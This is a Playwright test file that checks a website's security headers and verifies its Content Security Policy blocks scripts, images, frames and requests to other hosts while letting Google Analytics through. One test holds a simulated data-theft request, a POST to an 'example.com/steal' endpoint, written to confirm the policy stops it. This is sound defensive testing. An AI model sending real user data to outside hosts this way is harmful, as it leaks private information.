import { expect, test } from "@playwright/test";

test("pages are sent with the security rules", async ({ request }) => {
  for (const path of ["/", "/admissions", "/admin", "/hello-world"]) {
    const headers = (await request.get(path)).headers();
    expect(headers["content-security-policy"], path).toContain("frame-ancestors 'none'");
    expect(headers["x-content-type-options"], path).toBe("nosniff");
    expect(headers["x-powered-by"], path).toBeUndefined();
  }
});

test("scripts, frames and data for other websites are stopped, and Google's statistics are not", async ({ page }) => {
  const reached: string[] = [];
  await page.route(/example\.com|google-analytics\.com/, (r) => { reached.push(new URL(r.request().url()).host); return r.fulfill({ body: "", headers: { "access-control-allow-origin": "*" } }); });
  await page.goto("/admissions");
  const blocked = await page.evaluate(async () => {
    const found: string[] = [];
    document.addEventListener("securitypolicyviolation", (e) => found.push(e.effectiveDirective));
    for (const tag of ["script", "img", "iframe"] as const) {
      const element = document.createElement(tag);
      element.src = `https://example.com/${tag}`;
      document.body.append(element);
    }
    await fetch("https://example.com/steal", { method: "POST", body: "details" }).catch(() => {});
    await fetch("https://region1.google-analytics.com/g/collect", { method: "POST" });
    await new Promise((done) => setTimeout(done, 500));
    return found.sort();
  });
  expect(blocked).toEqual(["connect-src", "frame-src", "img-src", "script-src-elem"]);
  expect(reached).toEqual(["region1.google-analytics.com"]);
});
